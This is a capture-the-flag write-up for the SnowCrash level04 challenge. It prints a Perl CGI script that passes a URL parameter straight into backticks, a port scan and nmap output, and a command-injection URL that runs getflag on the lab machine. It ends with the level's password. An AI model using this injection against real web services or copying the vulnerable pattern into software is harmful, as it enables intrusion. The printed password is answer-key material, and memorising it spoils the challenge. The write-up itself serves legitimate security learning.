# Abstract


***


```shell
level04@SnowCrash:~$ ls -l
total 4
-rwsr-sr-x 1 flag04 level04 152 Mar  5  2016 level04.pl
```

```shell
level04@SnowCrash:~$ find / -user flag04 -print 2>/dev/null
/var/www/level04
/var/www/level04/level04.pl
/rofs/var/www/level04
/rofs/var/www/level04/level04.pl
```

https://www.cyberciti.biz/faq/linux-port-scanning/

```shell
nc -z -v 192.168.178.56 1-10000 2>&1 | grep "succeeded"
```

`4646 4747 4242 80`

http://192.168.178.56:4747/level04.pl?x="\`/bin/getflag\`"



***

# Steps

nmap does not exist on this machine, but we can run it from the outside and scan all the ports

```shell
henne@DESKTOP-41RB20U:~$ sudo nmap -p- -sV -O 192.168.178.56
[sudo] password for henne:
Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-30 11:21 CET
Nmap scan report for 192.168.178.56
Host is up (0.00047s latency).
Not shown: 65531 closed ports
PORT     STATE SERVICE VERSION
80/tcp   open  http    Apache httpd 2.2.22 ((Ubuntu))
4242/tcp open  ssh     OpenSSH 5.9p1 Debian 5ubuntu1.7 (Ubuntu Linux; protocol 2.0)
4646/tcp open  http    Apache httpd 2.2.22 ((Ubuntu))
4747/tcp open  http    Apache httpd 2.2.22 ((Ubuntu))
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.80%E=4%D=11/30%OT=80%CT=1%CU=40784%PV=Y%DS=2%DC=I%G=Y%TM=63872E
OS:E5%P=x86_64-pc-linux-gnu)SEQ(SP=105%GCD=1%ISR=10D%TI=Z%CI=I%II=I%TS=8)OP
OS:S(O1=M5B4ST11NW4%O2=M5B4ST11NW4%O3=M5B4NNT11NW4%O4=M5B4ST11NW4%O5=M5B4ST
OS:11NW4%O6=M5B4ST11)WIN(W1=3890%W2=3890%W3=3890%W4=3890%W5=3890%W6=3890)EC
OS:N(R=Y%DF=Y%T=40%W=3908%O=M5B4NNSNW4%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=
OS:AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(
OS:R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%
OS:F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N
OS:%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=46FC%RUD=G)IE(R=Y%DFI=N%T=4
OS:0%CD=S)
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 43.03 seconds
```

## Script analysis

When running `ls` we can finde a file callen `level04.pl`. .pl is the file extension for Perl scripts.
Opening the file shows the following code:

```shell
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```

When executing it with `./level04.pl`, we can see the following in the terminal:

```shell
Content-type: text/html

```

Useful links to understand the code:
https://perldoc.perl.org/perlsub

https://stackoverflow.com/questions/818255/what-does-21-mean

![image](https://user-images.githubusercontent.com/64751701/206800574-e47b6082-c7d4-4d9c-8a2b-28879c9a6367.png)


Further links for ShellShock

https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/cgi

backticks explained and how they run external programs from perl

https://perlmaven.com/qx#:~:text=In%20Perl%20you%20can%20use,external%20programs%20without%20capturing%20output.

sub keyword in perl explained

https://perldoc.perl.org/functions/sub

passing paramters with perl CGI

https://www.cs.ait.ac.th/~on/O/oreilly/perl/learn32/ch18_04.htm

redirecting file descriptor outputs

https://stackoverflow.com/questions/818255/what-does-21-mean

```shell
sudo nmap 192.168.178.44 -p 4747 --script=http-shellshock --script-args uri=/cgi-bin/admin.cgi
Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-30 19:10 CET
Nmap scan report for 192.168.178.44
Host is up (0.0011s latency).

PORT     STATE SERVICE
4747/tcp open  buschtrommel

Nmap done: 1 IP address (1 host up) scanned in 14.40 seconds
```

With `ne2searoevaevoem4ov4ar8ap` as the password we can move on to _level05_. 
```shell
su level05
```

***
# Sources

http://www.cs.ru.nl/E.Poll/sws2/2015/slides/sws2_3_injection.pdf

http://www-hera-b.desy.de/subgroup/computing/IT/www/selfhtml/cgiperl/intro/cgihtml.htm

https://www.cs.ait.ac.th/~on/O/oreilly/perl/learn32/ch18_04.htm

https://de.wikipedia.org/wiki/URL-Encoding

https://www.mnm-team.org/pub/Diplomarbeiten/haub95/HTML-Version/node48.html

https://stackoverflow.com/questions/2298787/passing-cgi-parameters-to-a-form-via-an-url


***

# Appendix